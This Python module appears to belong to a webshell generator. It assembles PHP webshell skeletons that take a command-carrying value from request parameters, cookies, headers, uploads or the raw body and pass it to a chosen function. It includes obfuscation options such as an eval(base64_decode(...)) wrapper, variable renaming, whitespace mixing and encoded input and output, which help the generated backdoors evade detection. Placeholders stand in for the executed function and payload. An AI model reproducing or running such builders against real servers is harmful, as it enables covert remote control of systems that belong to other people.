"""PHP skeleton builder (pure ``WebshellSpec -> str``).

Generated text uses placeholders.  No command is executed and this builder
writes no file or fetches any value.
"""

from __future__ import annotations

from ..encoders import wrap_output, wrap_param
from ..obfuscators import IDENTIFIER_RE, OBFUSCATION_IDS, plan_php_call, valid_identifier
from ..spec import WebshellSpec

_BASE64_EVAL_SKELETON = "<?php eval(base64_decode('__B64_CODE__')); ?>"


def php_parameter_source(spec: WebshellSpec) -> str:
    raw_name = (spec.param_name or "").strip()
    valid = bool(IDENTIFIER_RE.fullmatch(raw_name))
    param = raw_name if valid else "__PARAM__"
    source = (spec.param_source or "GET").upper()
    if source == "GET":
        return f"$_GET['{param}']"
    if source == "POST":
        return f"$_POST['{param}']"
    if source == "COOKIE":
        return "$_COOKIE['" + param + "']"
    if source == "HEADER":
        upper = raw_name.upper().replace("-", "_") if valid else "__PARAM_UPPER__"
        return f"$_SERVER['HTTP_{upper}']"
    if source == "REQUEST":
        return f"$_REQUEST['{param}']"
    if source == "FILES":
        return f"$_FILES['{param}']['tmp_name']"
    if source == "RAW_BODY":
        return "file_get_contents('php://input')"
    return f"$_GET['{param}']"


def build_php(spec: WebshellSpec) -> str:
    selected_obfs = [item for item in spec.obfuscation if item in OBFUSCATION_IDS]
    # This option intentionally replaces the whole skeleton and keeps the
    # base64 placeholder untouched.
    if "base64_eval" in selected_obfs:
        return _BASE64_EVAL_SKELETON

    var_name = valid_identifier((spec.var_name or "").strip(), "__VAR__")
    if "var_obfuscate" in selected_obfs:
        var_name = "_a"
    func_name = valid_identifier((spec.func_name or "").strip(), "__FUNC__")

    param_expression = wrap_param(php_parameter_source(spec), spec.param_encoding)
    assignment = f"${var_name}={param_expression};"
    plan = plan_php_call(func_name, var_name, selected_obfs)
    statements = [assignment, *plan.statements]

    if spec.output_encoding in ("base64", "hex"):
        statements.append(wrap_output(plan.call_expression(), spec.output_encoding))
    else:
        statements.append(plan.call_statement())

    if "whitespace_mix" in selected_obfs:
        body = "\n\t" + ";\n\t".join(item.rstrip(";") for item in statements) + ";\n"
    else:
        body = " ".join(statements)
    return f"<?php {body} ?>"
